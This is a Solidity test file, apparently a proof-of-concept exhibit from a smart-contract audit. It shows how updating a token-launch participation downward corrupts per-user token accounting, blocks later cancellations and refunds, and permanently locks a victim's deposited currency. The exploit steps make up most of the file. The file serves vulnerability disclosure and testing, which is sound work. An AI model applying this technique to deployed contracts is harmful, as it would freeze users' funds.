// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_312_L01_r2 is ExhibitHarness {
    bytes32 constant UID = "victimUser";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupGroup();

        bytes32 pA = "participationA";
        bytes32 pB = "participationB";
        _participate(user1, pA);
        _participate(user1, pB);

        _victim(user1);
        _protocol(address(launch));

        // Fresh legitimate cancel (of a different participation) must succeed before the attack
        vm.prank(user1);
        bool okBefore = _probe("cancel", address(launch), _cancelCalldata(pB));
        assertTrue(okBefore, "cancel before attack failed");

        _attacker(user1);

        // Attack: user updates participation A downward. userTokens is decremented by the
        // CURRENCY refund delta (2x token delta at price 2) instead of the token delta,
        // corrupting the per-user token accounting.
        bytes32 pC = "participationC";
        UpdateParticipationRequest memory ur = _updateReq(pA, pC);
        bytes memory usig = _signRequest(abi.encode(ur));
        vm.prank(user1);
        launch.updateParticipation(ur, usig);

        // Accounting is now wrong: stored user tokens = 0 while participation C holds 500e18 tokens
        assertEq(launch.getUserTokensByLaunchGroup(testLaunchGroupId, UID), 0, "accounting not corrupted");

        // Fresh legitimate cancel of the updated participation now reverts (underflow)
        vm.prank(user1);
        bool okAfter = _probe("cancel", address(launch), _cancelCalldata(pC));
        assertFalse(okAfter, "cancel after attack unexpectedly succeeded");

        // Funds are permanently locked: even the refund path reverts
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
        ClaimRefundRequest memory cr = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pC,
            userId: UID,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory csig = _signRequest(abi.encode(cr));
        uint256 balBefore = currency.balanceOf(user1);
        vm.prank(user1);
        try launch.claimRefund(cr, csig) {
            fail("claimRefund should have reverted");
        } catch {}
        assertEq(currency.balanceOf(user1), balBefore, "victim balance changed");
        // 1000e18 currency of the victim stays stuck in the contract
        assertEq(currency.balanceOf(address(launch)), 1000e18, "locked funds mismatch");
    }

    function _setupGroup() private {
        _setupLaunchGroup();
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId, address(currency), CurrencyConfig({tokenPriceBps: 2 * 10 ** 18, isEnabled: true})
        );
        LaunchGroupSettings memory s = launch.getLaunchGroupSettings(testLaunchGroupId);
        s.minTokenAmountPerUser = 0;
        launch.setLaunchGroupSettings(testLaunchGroupId, s);
        vm.stopPrank();
        vm.prank(admin.addr);
        currency.transfer(user1, 4000 * 10 ** 18);
    }

    function _participate(address u, bytes32 pid) private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: UID,
            userAddress: u,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(u);
        currency.approve(address(launch), 2000 * 10 ** 18);
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _cancelCalldata(bytes32 pid) private view returns (bytes memory) {
        CancelParticipationRequest memory r = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: UID,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        return abi.encodeCall(Launch.cancelParticipation, (r, _signRequest(abi.encode(r))));
    }

    function _updateReq(bytes32 prevId, bytes32 newId) private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: UID,
            userAddress: user1,
            tokenAmount: 500 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
